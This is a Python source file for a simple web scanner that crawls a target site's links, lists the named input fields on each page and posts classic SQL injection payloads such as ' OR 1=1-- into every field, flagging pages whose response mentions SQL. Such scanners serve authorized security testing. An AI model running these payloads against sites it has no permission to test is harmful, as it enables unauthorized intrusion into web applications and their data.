import requests
from urllib.parse import urlparse, urljoin
from .helpers.fuzz_format import fuzzy_format
from bs4 import BeautifulSoup
  
class SQLDetection:

    def __init__(self):
        self.session = requests.Session()
        self.fuzzy_format = fuzzy_format()
  

    def __embed_link_enum(self, url):
        print(f"Performing embedded link enumeration for: {url}")
        try:
            response = self.session.get(url, timeout=10)
            print(response)
            if response.status_code != 200:
                print(f"Unable to enumerate links from {url}. Status: {response.status_code}")
                return []

            soup = BeautifulSoup(response.text, 'html.parser')
            link_arr = []
            for tag in soup.find_all('a', href=True):
                href = tag['href'].strip()
                if not href:
                    continue
                normalized_href = urljoin(url, href)
                link_arr.append(normalized_href)

            return link_arr
        except requests.RequestException as e:
            print(f"Error during embedded link enumeration: {e}")
            return []


    def detect_page_input(self, url): 
        print(f"Detecting input fields on page: {url}")
        try:
            response = self.session.get(url, timeout=10)
            if response.status_code != 200:
                print(f"Unable to access {url} for input detection. Status: {response.status_code}")
                return []

            soup = BeautifulSoup(response.text, 'html.parser')
            input_fields = []
            for input_tag in soup.find_all('input'):
                input_type = input_tag.get('type', 'text').lower()
                input_name = input_tag.get('name', '')
                if input_name:
                    input_fields.append((input_type, input_name))

            print(f"Found {len(input_fields)} input fields on the page.")
            for x in range(len(input_fields)):
                print(f"Input Field {x+1}: Type: {input_fields[x][0]}, Name: {input_fields[x][1]}")

            return input_fields
        except requests.RequestException as e:
            print(f"Error during page input detection: {e}")
            return []

   
    def detect_sql_injection(self, url,field_name):
        print(f"Detecting SQL Injection on {url} for field: {field_name}")
        payloads = ["' OR '1'='1", "' OR '1'='1' -- ", "' OR '1'='1' /* ", "' OR 1=1--", "' OR 1=1#", "' OR 1=1/*"]
        vulnerable = False

        for payload in payloads:
            data = {field_name: payload}
            try:
                response = self.session.post(url, data=data, timeout=10)
                if response.status_code == 200 and "sql" in response.text.lower():
                    print(f"Potential SQL Injection vulnerability detected with payload: {payload}")
                    vulnerable = True
                    break
            except requests.RequestException as e:
                print(f"Error during SQL Injection detection: {e}")
                continue

        if not vulnerable:
            print("No SQL Injection vulnerabilities detected with the tested payloads.")
    




    def request_and_enumeration(self, url):
        url = self.fuzzy_format._normalize_url(url)
        if not url:
            print("ERROR: URL must be a non-empty string")
            return

        try:
            response = requests.get(url, timeout=10)
            if response.status_code == 200:
                print(f"URL: {url} base target domain is reachable!")
            else:
                print(f"URL: {url} base target domain is not reachable. Status: {response.status_code}")
                return
        except requests.RequestException as e:
            print(f"Error reaching URL: {url} - {e}")
            return

        try:
            parsed_base = urlparse(url)
            print(f"Parsed base URL: {parsed_base}\n")
            base_domain = f"{parsed_base.scheme}://{parsed_base.netloc}"
            print(f"Base domain: {base_domain}\n")
        except Exception as e:
            print(f"Error parsing URL: {url} - {e}")
            return

        try:
            found_links = self.__embed_link_enum(url)
            print(f"Found {len(found_links)} embedded links in the target URL.")
            for x in range(len(found_links)):
                print("---------------------------------------------")
                print(f"{x+1} > Embedded Link {x+1}: {found_links[x]}\n")
                print(f"Performing input detection for embedded link: {found_links[x]}")
                print("---------------------------------------------")
                input_fields = self.detect_page_input(found_links[x])
                if input_fields:
                    for field in input_fields:
                        self.detect_sql_injection(found_links[x], field[1])
                 


        except Exception as e:
            print(f"Error during embedded link enumeration: {e}")
        


